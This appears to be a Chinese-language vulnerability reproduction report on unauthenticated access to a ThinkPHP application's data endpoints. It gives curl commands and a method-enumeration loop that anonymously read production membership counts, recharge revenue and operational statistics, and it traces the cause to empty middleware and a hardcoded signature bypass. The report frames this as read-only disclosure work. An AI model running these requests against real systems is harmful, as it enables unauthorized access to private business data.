# simpleapi 业务数据接口无鉴权：匿名读取生产会员规模、充值营收与运营统计

> 归类：unauthorized（越权/未授权访问业务数据面）
> 适用：同机部署多套 PHP 应用、其中一套（本例 simpleapi）漏挂全局鉴权中间件，且存在 ThinkPHP 自动绑定到控制器的 `public` 业务方法

## 0. 一句话原理

应用没有全局鉴权中间件（`config/middleware.php` 为空、`app/middleware.php` 全注释），`Data` 控制器连 `BaseController` 都不继承，`Report` 控制器方法也不校验身份/签名；ThinkPHP 的 URL→控制器方法自动绑定把「方法名即入口」变成零凭证数据面。应用自带的 `checkSign`（硬编码 key 的 MD5）又被 `BaseController` 里的 `skipSign=true` 与硬编码 `fakeSign` 短路，等于整套应用对外裸奔。

## 1. 前置条件

- 目标可达；需带正确 `Host`（本例为独立 vhost），或访问该应用直绑的另一个 IP。
- 无需账号 / Cookie / Token / 签名 / CSRF。
- 本机若有系统代理：`--noproxy '*'`，否则可能落到 CDN 首页。
- `-g` 必须加（部分回读/参数接口带 `[]`，不加会被 curl 当通配符展开）。
- 请求节奏：单线程、间隔 ≥8s；**全程只读**，不导出 PII、不写库、不触发写方法。

## 2. 复现步骤

```bash
T=http://<IP>            # 目标地址
VH=<APP_VHOST>           # 该应用绑定的 vhost（IP 直绑时可省略 Host 头）
C="curl -g -sS --noproxy '*' -H Host:$VH"
```

### 2.1 阴性对照（排除统一兜底页 / 错误 vhost）

```bash
$C -i "$T/Index/zzq7x9"
```

期望：

```
HTTP/1.1 404 Not Found
<h1>方法不存在:app\controller\Index->zzq7x9()</h1>
```

且 trace/报错里加载的文件路径落在**该应用的 root**（如 `/home/<app>/*`）下 —— 证明请求命中的是目标应用，控制器真实存在，404 是「方法不存在」而不是「路由整片不存在」。

### 2.2 会员规模与日活/注册统计（零凭证）

```bash
$C "$T/Data/info"
```

期望 200，正文：

```json
{"date":"<当日>","register":599,"login":29883,
 "normal_member":28631656,"vip_member":466172,"lifetime_member":1187950}
```

数据来自生产会员库（该控制器直接 `Db::connect('<生产库别名>')` 查 `users` 并 `return json`）。

### 2.3 三站点充值订单量与营收金额

```bash
$C "$T/Data/orderinfo"
```

期望 200：

```json
{"site1_charge_total":22,"site1_charge_success":8,"site1_charge_amount":274,
 "site2_charge_total":18,"site2_charge_success":10,"site2_charge_amount":294,
 "site3_charge_total":32,"site3_charge_success":13,"site3_charge_amount":385}
```

### 2.4 内容分区运营统计（大包）

```bash
$C "$T/Report/lastdayJson" -o lastday.json && wc -c lastday.json
```

期望 200，约 30KB+（本例 32603B），结构形如：

```json
{"vipzhuanqu":[{"name":"总数","value":0}],"zaixiandianying":[],"tesezhuanqu":[]}
```

### 2.5 继续枚举同一控制器的其它方法（低成本、只读）

```bash
for m in info orderinfo test index stat list user charge report; do
  out=$(mktemp); code=$($C -o "$out" -w '%{http_code}' "$T/Data/$m")
  grep -q '方法不存在' "$out" && echo "  - Data/$m 404-notexist" || echo "!! Data/$m $code $(wc -c <"$out")B"
done
```

判据同 2.1：返回「方法不存在」的视为不存在，200 且带业务 JSON 的才是真实入口。`Report` 控制器同理。

## 3. 源码侧确证（有任意文件读/命令会话时，用来解释「为什么裸奔」）

- `config/middleware.php` 为空数组；`app/middleware.php` 全部注释 → 无全局鉴权。
- `app/controller/Data.php`：`class Data`（不 `extends BaseController`），`info()` / `orderinfo()` 直接连生产库查询后 `return json(...)`。
- `app/controller/BaseController.php:41-44`：`skipSign = true`、`fakeSign = <REDACTED>`、`signKey = <REDACTED>`（硬编码）。
- `app/controller/Index.php`：`statistics()` 里 `if ($valid != 1) {...}` 被注释 → 校验被摘。
- nginx vhost：`listen 80; server_name <IP2> <APP_VHOST>; root /home/simpleapi/public;`

## 4. 判据（怎么算成立）

1. 目标方法返回 200 且正文是**业务真实数据**（日期为当日、数值量级与站点规模自洽）；
2. 不存在的同名方法返回 404 + `方法不存在:app\controller\X->zzz()`，且加载路径落在本应用 root（阴性对照与真实入口不同）；
3. 请求头里**没有任何** Cookie / Authorization / token / sign；
4. 有源码时，能对上「全局中间件为空 + 控制器不继承 Base 或 skipSign=true」这一根因。

## 5. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 200 但内容是某站首页/静态页 | 命中了默认 vhost → 加 `Host: <APP_VHOST>`，或直连该应用绑定的 IP；本机代理需 `--noproxy '*'` |
| 404「控制器不存在」 | 控制器名大小写/路径不对；试 `/index.php/Data/info`、`?s=/Data/info` |
| 302 跳登录 / 401 | 该应用确实挂了鉴权，或命中的是同机另一套应用（换 Host/端口确认） |
| 200 但返回 `{"code":...}` 签名错误 | 命中了需要签名的兄弟应用路径；确认目标 root 与控制器归属 |
| `/Data/info` 500 | 生产库不可达或连接别名缺失（路由在、下游挂），看 HTTP 码与报错行区分 |

## 6. 边界与注意

- 只读三接口已足以证明越权；**不要**调用 `/Demo/` 下的 `login/paylist/recharge/resetpass/bill/forgetpass` 等写/代理方法，避免改生产数据。
- 统计接口只回聚合值，不提供按用户检索；不要试图用它枚举 PII。
- 不要把返回的手机号/账号/订单明细写进报告（本类接口也没有）。
- 不同应用同一主机上大量存在「主站有鉴权、旁路应用没有」的情况，根因是中间件写在应用级而非网关级。

## 7. 脱敏说明

签名密钥、fakeSign、DB 别名、真实 vhost 与 IP 在正文中以占位符/`<REDACTED>` 表示；实际复现时由目标现场配置给出。
